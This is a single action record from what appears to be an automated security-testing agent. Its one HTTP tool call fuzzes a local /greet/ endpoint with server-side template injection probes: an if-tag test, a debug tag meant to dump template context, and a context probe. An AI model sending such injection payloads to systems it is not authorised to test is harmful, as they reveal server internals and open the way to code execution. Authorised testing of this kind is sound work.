# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":3,"packet":"GET /greet/?name={{params(p)}} HTTP/1.1\r\nHost: localhost:32774\r\nUser-Agent: Mozilla/5.0\r\n\r\n","variables":{"p":["{%25+if+1+%25}YES{%25+endif+%25}","{%25+debug+%25}","{{%25+context+%25}}"]}},"identifier":"ssti_debug_tag"}
```

